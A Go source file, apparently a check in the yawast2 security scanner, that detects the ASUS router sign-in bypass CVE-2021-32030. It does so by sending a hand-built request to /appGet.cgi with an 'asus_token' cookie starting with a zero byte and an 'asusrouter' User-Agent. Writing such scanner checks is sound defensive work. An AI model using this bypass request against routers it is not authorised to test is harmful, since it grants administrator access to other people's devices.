package apps

import (
	"bytes"
	"context"
	"net/http"
	"net/url"
	"regexp"

	"github.com/adcaudill/yawast2/internal/engine"
	"github.com/adcaudill/yawast2/internal/httpx"
	"github.com/adcaudill/yawast2/internal/inject"
	"github.com/adcaudill/yawast2/pkg/finding"
)

func init() { engine.Register(ASUS{}) }

const (
	ruleASUSSignIn = "app.asus.cve-2021-32030"
	asusPage       = "/appGet.cgi"
	asusQuery      = "hook=nvram_get(productid)"
)

// asusProduct is appGet.cgi's answer with the router's model.
var asusProduct = regexp.MustCompile(`^\s*\{\s*"productid":\s*"([A-Za-z0-9][\w. +-]*)"`)

// ASUS checks ASUS's routers for CVE-2021-32030 (GT-AC2900, Lyra Mini): for
// a User-Agent starting "asusrouter", the session's token is also compared
// with the one given to IFTTT, which is empty when IFTTT isn't used, and a
// cookie that starts with a zero byte is empty too. The probe asks for the
// model's name that way, then with a token without the zero byte, which must
// be refused: one failed sign-in, of the five in a row that lock an address
// out for five minutes. Validated on the GT-AC2900 3.0.0.4.386.41793 in
// test/labs/firmware.
type ASUS struct{}

func (ASUS) Meta() engine.Meta {
	return engine.Meta{
		ID:   "apps.asus",
		Name: "ASUS router sign-in bypass (CVE-2021-32030)",
		Description: "On ASUS routers, asks for the model's name with a session token that starts with a zero byte, as the " +
			"ASUS app: the name in the answer, when another token is refused, means anyone is signed in as the administrator.",
		Phase:         engine.PhaseActive,
		Intrusiveness: engine.Safe,
		Tags:          []string{"apps", "asus", "device", "auth-bypass"},
		Rules:         []string{ruleASUSSignIn},
	}
}

func (ASUS) Run(ctx context.Context, env *engine.Env) error {
	found := false
	for _, ex := range pages(env) {
		found = found || bytes.Contains(ex.Body, []byte("/Main_Login.asp"))
	}
	if !found {
		return nil
	}
	name := inject.Letters(8)
	ex, err := asusGet(ctx, env, "\x00"+name)
	if err != nil {
		return nil
	}
	m := asusProduct.FindSubmatch(ex.Body)
	if m == nil {
		return nil
	}
	if ctl, err := asusGet(ctx, env, name); err != nil || asusProduct.Match(ctl.Body) {
		return nil // it tells anyone
	}
	ev := ex.Evidence()
	ev.Payload, ev.Highlight = `Cookie: asus_token=\0`+name, string(m[0])
	ev.Data = map[string]string{"model": string(m[1]),
		"shown": "with a session token that starts with a zero byte, the router answered as if signed in, with its model (" +
			string(m[1]) + "); the same token without the zero byte was refused"}
	env.Emit(finding.Finding{RuleID: ruleASUSSignIn, Confidence: finding.ConfidenceCertain,
		Location: finding.Location{URL: env.Target.ResolveReference(&url.URL{Path: asusPage}).String(), Method: http.MethodGet,
			Parameter: "asus_token", ParameterIn: "cookie"}, Evidence: ev})
	return nil
}

// asusGet asks for the router's model with a session token, as the ASUS app.
// The request is written by hand: Go's client won't send a zero byte.
func asusGet(ctx context.Context, env *engine.Env, token string) (*httpx.Exchange, error) {
	u := env.Target.ResolveReference(&url.URL{Path: asusPage, RawQuery: asusQuery})
	h := http.Header{"User-Agent": {"asusrouter--"}, "Referer": {env.Target.Scheme + "://" + env.Target.Host + "/"},
		"Cookie": {"asus_token=" + token + "; clickedItem_tab=0"}}
	raw := "GET " + u.RequestURI() + " HTTP/1.1\r\nHost: " + env.Target.Host + "\r\nUser-Agent: " + h.Get("User-Agent") +
		"\r\nReferer: " + h.Get("Referer") + "\r\nCookie: " + h.Get("Cookie") + "\r\nConnection: close\r\n\r\n"
	return env.HTTP.SendRaw(ctx, env.Target, []byte(raw),
		&http.Request{Method: http.MethodGet, URL: u, Host: env.Target.Host, Proto: "HTTP/1.1", ProtoMajor: 1, ProtoMinor: 1, Header: h})
}
